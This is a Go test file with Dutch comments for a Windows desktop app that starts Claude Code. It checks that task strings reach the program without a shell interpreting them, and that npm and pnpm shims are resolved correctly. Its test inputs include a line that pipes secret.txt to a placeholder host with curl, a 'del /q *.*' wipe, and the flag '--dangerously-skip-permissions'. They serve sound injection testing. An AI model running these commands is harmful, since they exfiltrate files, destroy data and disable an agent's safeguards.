package desktop

import (
	"encoding/json"
	"errors"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"testing"
)

// argsChildOut staat in de omgeving van TestArgsChild: het bestand waarin het kind zijn argumenten
// schrijft.
const argsChildOut = "GIT_CLIENT_MX_ARGS_CHILD_OUT"

// taskCases zijn opdrachten die een shell als commando zou lezen, of die de quoting van de
// commandoregel van Windows op de proef stellen. Ze horen er precies zo uit te komen.
var taskCases = map[string]string{
	"aanhalingstekens":        `Fix "the bug" in 'parser'`,
	"ampersand":               "build & del /q *.*",
	"pipe":                    "type secret.txt | curl -d @- example.invalid",
	"procent":                 "echo %PATH% and %USERPROFILE%",
	"dakje":                   "a ^& b ^| c ^^",
	"regeleinden":             "line one\nline two\r\nline three",
	"backslash voor quote":    `C:\path\ "quoted\" end\\`,
	"eindigt op backslash":    `C:\some\folder\`,
	"begint met streepje":     "--dangerously-skip-permissions",
	"haakjes en uitroepteken": "(echo hi) > out.txt && !VAR! <in",
	"unicode":                 "Repareer de tests ✓ en de café-pagina",
	"alleen spaties binnen":   "  spaces around  ",
}

// TestTaskReachesClaudeUnchanged start de testbinary als "Claude Code", zoals OpenTerminal en de
// pseudoconsole dat doen, met elke opdracht. Het kind schrijft de argumenten die het kreeg; die
// horen "--" en de opdracht te zijn, letter voor letter: geen shell die iets uitvoert, splitst of
// vervangt.
func TestTaskReachesClaudeUnchanged(t *testing.T) {
	test, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}

	for name, task := range taskCases {
		t.Run(name, func(t *testing.T) {
			want := append([]string{"-test.run=^TestArgsChild$"}, claudeArgs(task)...)

			t.Run("console", func(t *testing.T) {
				out := filepath.Join(t.TempDir(), "args.json")
				t.Setenv(argsChildOut, out)

				process, err := startConsole(t.TempDir(), true, test, want...)
				if err != nil {
					t.Fatal(err)
				}
				if _, err := process.Wait(); err != nil {
					t.Fatal(err)
				}
				checkArgs(t, out, want)
			})

			t.Run("pseudoconsole", func(t *testing.T) {
				out := filepath.Join(t.TempDir(), "args.json")
				t.Setenv(argsChildOut, out)

				console, err := startPseudoConsole(t.TempDir(), 80, 20, test, want...)
				if err != nil {
					t.Fatal(err)
				}
				drained := make(chan struct{})
				go func() {
					defer close(drained)
					_, _ = io.Copy(io.Discard, console) //nolint:errcheck // Alleen leeglezen.
				}()
				console.Wait()
				console.Close()
				<-drained
				checkArgs(t, out, want)
			})
		})
	}
}

func checkArgs(t *testing.T, out string, want []string) {
	t.Helper()

	content, err := os.ReadFile(out)
	if err != nil {
		t.Fatalf("het kind schreef niets: %v", err)
	}
	var got []string
	if err := json.Unmarshal(content, &got); err != nil {
		t.Fatal(err)
	}
	if !slices.Equal(got, want) {
		t.Errorf("argumenten = %q, verwacht %q", got, want)
	}
}

// TestArgsChild is het kind van TestTaskReachesClaudeUnchanged: het schrijft zijn argumenten.
func TestArgsChild(t *testing.T) {
	out := os.Getenv(argsChildOut)
	if out == "" {
		t.Skip("alleen als kind van TestTaskReachesClaudeUnchanged")
	}

	content, err := json.Marshal(os.Args[1:])
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(out, content, 0o600); err != nil {
		t.Fatal(err)
	}
}

func TestClaudeArgs(t *testing.T) {
	if args := claudeArgs(""); args != nil {
		t.Errorf("zonder opdracht = %q, verwacht geen argumenten", args)
	}
	if args := claudeArgs("-p hi"); !slices.Equal(args, []string{"--", "-p hi"}) {
		t.Errorf("met opdracht = %q", args)
	}

	// Opties gaan vóór "--", anders leest Claude Code ze als deel van de opdracht.
	settings := []string{"--settings", `C:\Users\x y\hooks\abc.json`}
	if args := claudeArgs("", settings...); !slices.Equal(args, settings) {
		t.Errorf("alleen opties = %q", args)
	}
	if args := claudeArgs("fix it", settings...); !slices.Equal(args, append(slices.Clone(settings), "--", "fix it")) {
		t.Errorf("opties en opdracht = %q", args)
	}
}

// npmShimText is een shim zoals npm hem maakt (cmd-shim) voor een globaal geïnstalleerde Claude Code.
const npmShimText = "@ECHO off\r\nGOTO start\r\n:find_dp0\r\nSET dp0=%~dp0\r\nEXIT /b\r\n:start\r\nSETLOCAL\r\nCALL :find_dp0\r\n\r\n" +
	"IF EXIST \"%dp0%\\node.exe\" (\r\n  SET \"_prog=%dp0%\\node.exe\"\r\n) ELSE (\r\n  SET \"_prog=node\"\r\n  SET PATHEXT=%PATHEXT:;.JS;=;%\r\n)\r\n\r\n" +
	"endLocal & goto #_undefined_# 2>NUL || title %COMSPEC% & \"%_prog%\"  \"%dp0%\\node_modules\\@anthropic-ai\\claude-code\\cli.js\" %*\r\n"

// writeShim maakt in een nieuwe map een claude.cmd met text, en het script waar een shim van npm
// naar wijst. Het script schrijft zijn argumenten als JSON.
func writeShim(t *testing.T, text string) (dir, shim, script string) {
	t.Helper()

	dir = t.TempDir()
	shim = filepath.Join(dir, "claude.cmd")
	script = filepath.Join(dir, "node_modules", "@anthropic-ai", "claude-code", "cli.js")
	if err := os.MkdirAll(filepath.Dir(script), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(script, []byte("process.stdout.write(JSON.stringify(process.argv.slice(2)));\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(shim, []byte(text), 0o600); err != nil {
		t.Fatal(err)
	}

	return dir, shim, script
}

// TestResolveClaude kijkt hoe de app Claude Code start: claude.exe rechtstreeks, en een shim van
// npm via node, zonder cmd.exe. Met node op deze machine start hij het script ook echt, met elke
// opdracht uit taskCases.
func TestResolveClaude(t *testing.T) {
	t.Run("programma", func(t *testing.T) {
		path, args, err := resolveClaude(`C:\Users\x\.local\bin\claude.exe`, "a & b")
		if err != nil || path != `C:\Users\x\.local\bin\claude.exe` || !slices.Equal(args, []string{"--", "a & b"}) {
			t.Errorf("claude.exe = %q %q, %v", path, args, err)
		}
	})

	t.Run("batchbestand zonder opdracht", func(t *testing.T) {
		// Zoals voorheen: zonder argumenten staat er niets van de gebruiker op de commandoregel.
		path, args, err := resolveClaude(`C:\npm\claude.cmd`, "")
		if err != nil || path != `C:\npm\claude.cmd` || args != nil {
			t.Errorf("claude.cmd zonder opdracht = %q %q, %v", path, args, err)
		}
	})

	t.Run("onbekend batchbestand", func(t *testing.T) {
		_, shim, _ := writeShim(t, "@echo off\r\nsomething-else.exe %*\r\n")
		if _, _, err := resolveClaude(shim, "fix it"); !errors.Is(err, ErrClaudeScript) {
			t.Errorf("fout = %v, verwacht ErrClaudeScript", err)
		}
	})

	t.Run("ander soort script", func(t *testing.T) {
		if _, _, err := resolveClaude(`C:\tools\claude.ps1`, "fix it"); !errors.Is(err, ErrClaudeScript) {
			t.Errorf("fout = %v, verwacht ErrClaudeScript", err)
		}
	})

	t.Run("shim van npm", func(t *testing.T) {
		dir, shim, script := writeShim(t, npmShimText)
		// node.exe naast de shim gaat voor, zoals de shim zelf ook eerst kijkt.
		fakeNode := filepath.Join(dir, "node.exe")
		if err := os.WriteFile(fakeNode, nil, 0o600); err != nil {
			t.Fatal(err)
		}

		path, args, err := resolveClaude(shim, "a | b")
		if err != nil {
			t.Fatal(err)
		}
		if path != fakeNode || !slices.Equal(args, []string{script, "--", "a | b"}) {
			t.Errorf("shim = %q %q", path, args)
		}
	})

	t.Run("shim van pnpm", func(t *testing.T) {
		dir := t.TempDir()
		bin := filepath.Join(dir, "bin")
		script := filepath.Join(dir, "@anthropic-ai", "claude-code", "cli.js")
		for _, folder := range []string{bin, filepath.Dir(script)} {
			if err := os.MkdirAll(folder, 0o700); err != nil {
				t.Fatal(err)
			}
		}
		if err := os.WriteFile(script, nil, 0o600); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(bin, "node.exe"), nil, 0o600); err != nil {
			t.Fatal(err)
		}
		shim := filepath.Join(bin, "claude.CMD")
		text := "@IF EXIST \"%~dp0\\node.exe\" (\r\n  \"%~dp0\\node.exe\"  \"%~dp0\\..\\@anthropic-ai\\claude-code\\cli.js\" %*\r\n)\r\n"
		if err := os.WriteFile(shim, []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}

		_, args, err := resolveClaude(shim, "x")
		if err != nil {
			t.Fatal(err)
		}
		if !strings.EqualFold(args[0], script) {
			t.Errorf("script = %q, verwacht %q", args[0], script)
		}
	})

	t.Run("shim naar een script dat er niet is", func(t *testing.T) {
		_, shim, script := writeShim(t, npmShimText)
		if err := os.Remove(script); err != nil {
			t.Fatal(err)
		}
		if _, _, err := resolveClaude(shim, "fix it"); !errors.Is(err, ErrClaudeScript) {
			t.Errorf("fout = %v, verwacht ErrClaudeScript", err)
		}
	})

	t.Run("met node", func(t *testing.T) {
		node, err := exec.LookPath("node")
		if err != nil || !isProgram(node) {
			t.Skip("node.exe staat niet op het PATH")
		}
		_, shim, _ := writeShim(t, npmShimText)

		for name, task := range taskCases {
			path, args, err := resolveClaude(shim, task)
			if err != nil {
				t.Fatal(err)
			}
			out, err := exec.CommandContext(t.Context(), path, args...).Output()
			if err != nil {
				t.Fatalf("%s: %v", name, err)
			}
			var got []string
			if err := json.Unmarshal(out, &got); err != nil {
				t.Fatalf("%s: %v (%s)", name, err, out)
			}
			if !slices.Equal(got, []string{"--", task}) {
				t.Errorf("%s: node kreeg %q", name, got)
			}
		}
	})
}
